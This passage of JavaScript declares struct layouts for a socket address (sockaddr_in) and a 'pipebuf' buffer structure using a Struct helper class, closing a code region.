  { type: 'Uint8', name: 'sin_family' },
  { type: 'Uint16', name: 'sin_port' },
  { type: 'Uint32', name: 'sin_addr' },
  { type: 'Uint8', name: 'sin_zero', count: 8 },
]);

const pipebuf = new Struct('pipebuf', [
  { type: 'Uint32', name: 'cnt' },
  { type: 'Uint32', name: 'in' },
  { type: 'Uint32', name: 'out' },
  { type: 'Uint32', name: 'size' },
  { type: 'Uint64', name: 'buffer' },
]);
//#endregion
